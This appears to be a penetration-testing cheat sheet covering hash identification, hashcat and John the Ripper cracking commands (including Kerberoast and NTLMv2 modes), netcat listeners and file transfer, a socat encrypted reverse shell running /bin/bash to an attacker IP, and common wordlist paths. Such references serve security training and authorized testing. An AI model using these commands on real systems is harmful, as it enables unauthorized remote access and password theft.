# 📚 Quick Reference Cheat Sheet

## 🔓 Password Cracking

> [!EXAMPLE] Identify Hash Type
> ```bash
> hash-identifier <hash>
> hashid <hash>
> name-that-hash -t <hash>
> ```

> [!CHECK] Common Hashcat Modes
> ```bash
> hashcat -m 0    # MD5
> hashcat -m 100  # SHA1
> hashcat -m 500  # MD5crypt ($1$)
> hashcat -m 1000 # NTLM
> hashcat -m 1800 # sha512crypt ($6$) – Linux /etc/shadow
> hashcat -m 3200 # bcrypt
> hashcat -m 5600 # NTLMv2 (Responder captures)
> hashcat -m 13100 # Kerberoast (TGS-REP)
> hashcat -m 18200 # AS-REP Roast (KRB5 AS-REP)
> ```

> [!EXAMPLE] Hashcat & John Execution
> ```bash
> # General hashcat command
> hashcat -m <mode> -a 0 hashes.txt /usr/share/wordlists/rockyou.txt --force
> hashcat -m <mode> -a 3 hashes.txt ?u?l?l?l?d?d?d?d    # Mask attack
> 
> # John the Ripper
> john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
> john --format=NT hashes.txt --wordlist=rockyou.txt
> john --show hashes.txt    # Show cracked passwords
> ```

## 🌐 Netcat & Socat

> [!EXAMPLE] Netcat Operations
> ```bash
> # Listen for connection
> nc -lvnp 4444
> rlwrap nc -lvnp 4444        # With history
> 
> # Connect to host
> nc -nv <IP> 4444
> 
> # File transfer (nc)
> # Receiver:
> nc -lvnp 4444 > received_file
> # Sender:
> nc -nv <IP> 4444 < file_to_send
> ```

> [!EXAMPLE] Socat Encrypted Reverse Shell
> ```bash
> # Attacker:
> socat -d -d OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork STDOUT
> # Target:
> socat OPENSSL:<IP>:443,verify=0 EXEC:/bin/bash
> ```

## 📂 Common Wordlists (Kali / Parrot)

> [!INFO] Essential Wordlist Paths
> ```text
> /usr/share/wordlists/rockyou.txt                  # Passwords (14M)
> /usr/share/seclists/Passwords/darkweb2017-top10000.txt
> /usr/share/seclists/Usernames/Names/names.txt
> /usr/share/seclists/Discovery/Web-Content/common.txt
> /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt
> /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
> /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt
> /usr/share/metasploit-framework/data/wordlists/unix_users.txt
> ```